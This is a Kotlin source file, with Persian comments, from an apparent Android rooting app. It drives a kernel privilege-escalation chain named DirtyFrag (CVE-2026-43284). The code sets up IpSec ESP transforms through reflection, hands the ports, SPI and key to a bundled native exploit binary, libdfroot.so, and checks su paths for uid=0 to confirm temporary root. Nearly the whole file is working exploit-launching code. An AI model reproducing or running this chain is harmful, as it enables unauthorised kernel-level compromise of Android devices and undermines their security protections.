package frb.axeron.manager.root

import android.content.Context
import java.io.File
import java.net.DatagramSocket
import java.net.InetAddress
import java.security.SecureRandom

/**
 * زنجیره DirtyFrag (CVE-2026-43284) — موتور libdfroot.so از nativeLibraryDir اجرا می‌شود.
 * تمام فراخوانی‌های IpSec با Reflection انجام می‌شود تا کامپایل مستقل از compileSdk باشد؛
 * هر خطای runtime گرفته شده و در لاگ ظاهر می‌شود.
 * پنجره اجرا حدود ۷۰ ثانیه است — در این مدت دوباره اجرا نکن.
 */
object DirtyFragActivator {

    fun activate(ctx: Context, onLog: (String) -> Unit): Boolean {
        val engine = File(ctx.applicationInfo.nativeLibraryDir, "libdfroot.so")
        if (!engine.exists() || engine.length() == 0L) {
            onLog("libdfroot.so در jniLibs/arm64-v8a نیست (نام باید دقیقاً libdfroot.so باشد)")
            return false
        }

        val uname = detectKernel(onLog)
        onLog("کرنل دستگاه: $uname")

        val esp = openEspReflective(ctx, onLog)
        if (esp == null) {
            onLog("ساخت IpSec transform ناموفق بود — لاگ بالا را ببین")
            return false
        }

        val cmd = "'" + engine.absolutePath + "'" +
                " --encap-port " + esp[0] +
                " --sender-port " + esp[1] +
                " --spi " + esp[2] +
                " --aes-key " + esp[3]
        onLog("[1/2] اجرای زنجیره DirtyFrag (تا ~۷۰ ثانیه صبر کن، دوباره اجرا نکن)...")
        val out = shell(cmd, 80_000L)
        out.lines().forEach { if (it.isNotBlank()) onLog("  $it") }

        onLog("[2/2] بررسی root...")
        var ok = probeRoot().contains("uid=0")
        if (!ok) {
            try { Thread.sleep(10_000L) } catch (_: InterruptedException) {}
            ok = probeRoot().contains("uid=0")
        }
        if (ok) {
            onLog("ROOT فعال شد (ephemeral) — اپ KernelSU را باز کن")
        } else {
            onLog("root تأیید نشد — اگر لاگ بالا SUCCESS داشت، Auto reboot را خاموش و دوباره reroot کن")
        }
        return ok
    }

    /**
     * ESP با Reflection: بازمی‌گرداند arrayOf(encapPort, senderPort, spi, aesKeyHex)
     * یا null در خطا. هیچ مرجع کامپایل‌زمانی به android.net.IpSec* وجود ندارد.
     */
    private fun openEspReflective(ctx: Context, onLog: (String) -> Unit): Array<Any>? = try {
        val ipsecClass = Class.forName("android.net.IpSecManager")
        val transformClass = Class.forName("android.net.IpSecTransform")
        val algorithmClass = Class.forName("android.net.IpSecAlgorithm")
        val builderClass = Class.forName("android.net.IpSecTransform\$Builder")

        val ipsec = ctx.getSystemService(Context.IPSEC_SERVICE)
            ?: ctx.getSystemService("ipsec")
            ?: error("IpSecManager service در دسترس نیست")

        // openUdpEncapsulationSocket()
        val encap = ipsecClass.getMethod("openUdpEncapsulationSocket").invoke(ipsec)
        val encapPort = (encap.javaClass.getMethod("getPort").invoke(encap)) as Int

        val dest = InetAddress.getByName("127.0.0.1")
        val sender = DatagramSocket(0, dest)
        val senderPort = sender.localPort

        // allocateSecurityParameterIndex(InetAddress)
        val spi = ipsecClass.getMethod("allocateSecurityParameterIndex", InetAddress::class.java)
            .invoke(ipsec, dest)
        val spiId = (spi.javaClass.getMethod("getSpi").invoke(spi)) as Int

        val rnd = SecureRandom()
        val encKey = ByteArray(32).also { rnd.nextBytes(it) }
        val authKey = ByteArray(32).also { rnd.nextBytes(it) }

        // IpSecAlgorithm(CRYPT_AES_CBC, key) / (AUTH_HMAC_SHA256, key, truncLen)
        val cryptField = algorithmClass.getField("CRYPT_AES_CBC").get(null) as String
        val authField = algorithmClass.getField("AUTH_HMAC_SHA256").get(null) as String
        val encAlg = algorithmClass.getConstructor(String::class.java, ByteArray::class.java)
            .newInstance(cryptField, encKey)
        val authAlg = algorithmClass.getConstructor(String::class.java, ByteArray::class.java, Int::class.javaPrimitiveType)
            .newInstance(authField, authKey, authKey.size * 4)

        // Builder: setEncryption, setAuthentication, setIpv4Encapsulation(socket, remotePort),
        //          buildTransportModeTransform(dest, spi)
        var b = builderClass.getConstructor(Context::class.java).newInstance(ctx)
        b = builderClass.getMethod("setEncryption", algorithmClass).invoke(b, encAlg)
        b = builderClass.getMethod("setAuthentication", algorithmClass).invoke(b, authAlg)
        b = builderClass.getMethod("setIpv4Encapsulation", encap.javaClass, Int::class.javaPrimitiveType)
            .invoke(b, encap, encapPort)
        val t = builderClass.getMethod(
            "buildTransportModeTransform", InetAddress::class.java, spi.javaClass
        ).invoke(b, dest, spi)

        // applyTransportModeTransform(DatagramSocket, direction, transform)
        val apply = ipsecClass.getMethod(
            "applyTransportModeTransform",
            DatagramSocket::class.java, Int::class.javaPrimitiveType, transformClass
        )
        val dirIn = resolveDirection("DIRECTION_IN", ipsecClass, transformClass, fallback = 0)
        val dirOut = resolveDirection("DIRECTION_OUT", ipsecClass, transformClass, fallback = 1)
        onLog("directions: IN=$dirIn OUT=$dirOut")

        apply.invoke(ipsec, sender, dirIn, t)
        apply.invoke(ipsec, sender, dirOut, t)

        val keyHex = StringBuilder()
        for (bKey in encKey) keyHex.append(String.format("%02x", bKey))

        // FIX اصلی: بعد از اعمال transformها، سوکت sender را می‌بندیم تا پورت آزاد شود؛
        // در غیر این صورت libdfroot.so با "Address already in use" روی همان پورت bind نمی‌تواند.
        // SAها در کرنل باقی می‌مانند چون IpSecTransform (t) و spi را close نمی‌کنیم.
        sender.close()
        onLog("sender socket بسته شد — پورت $senderPort برای موتور آزاد است")

        onLog("ESP آماده شد: encap=$encapPort sender=$senderPort spi=$spiId")

        arrayOf(encapPort, senderPort, spiId, keyHex.toString())
    } catch (e: Throwable) {
        val cause = e.cause?.let { " (cause: ${it.javaClass.simpleName}: ${it.message})" } ?: ""
        onLog("IpSec error: " + e.javaClass.simpleName + ": " + e.message + cause)
        null
    }

    /**
     * فیلد direction را از IpSecManager، سپس IpSecTransform می‌خواند؛
     * اگر هیچ‌کدام نبود، مقدار ثابت برمی‌گرداند (IN=0, OUT=1 در همه نسخه‌ها).
     */
    private fun resolveDirection(
        name: String,
        ipsecClass: Class<*>,
        transformClass: Class<*>,
        fallback: Int
    ): Int = try {
        ipsecClass.getField(name).get(null) as Int
    } catch (_: Throwable) {
        try {
            transformClass.getField(name).get(null) as Int
        } catch (_: Throwable) {
            fallback
        }
    }

    private fun probeRoot(): String {
        for (p in listOf(
            "su", "/system/bin/su", "/system/xbin/su",
            "/data/adb/ksu/bin/su", "/data/local/tmp/su"
        )) {
            val out = shell(
                p + " -c 'PATH=/system/bin:/system/xbin:/data/adb/ksu/bin id'", 10_000L
            ).trim()
            if (out.contains("uid=0")) return out
            if (out.isNotBlank() && !out.contains("not found") && !out.contains("inaccessible")) {
                return out
            }
        }
        return ""
    }

    private fun detectKernel(onLog: (String) -> Unit): String {
        val osVersion = System.getProperty("os.version").orEmpty()
        val procVersion = runCatching { File("/proc/version").readText().trim() }.getOrDefault("")
        if (procVersion.isNotEmpty()) onLog("/proc/version: $procVersion")
        return osVersion.ifBlank { procVersion.split(" ").getOrNull(2).orEmpty() }
    }

    private fun shell(cmd: String, timeoutMs: Long): String = try {
        val p = ProcessBuilder("/system/bin/sh", "-c", cmd).redirectErrorStream(true).start()
        val sb = StringBuilder()
        val reader = p.inputStream.reader()
        val buf = CharArray(4096)
        val deadline = System.currentTimeMillis() + timeoutMs
        while (System.currentTimeMillis() < deadline) {
            if (reader.ready()) {
                val n = reader.read(buf)
                if (n < 0) break
                sb.append(buf, 0, n)
            } else {
                Thread.sleep(200L)
            }
        }
        p.waitFor()
        sb.toString()
    } catch (e: Exception) {
        "shell error: " + e.message
    }
}
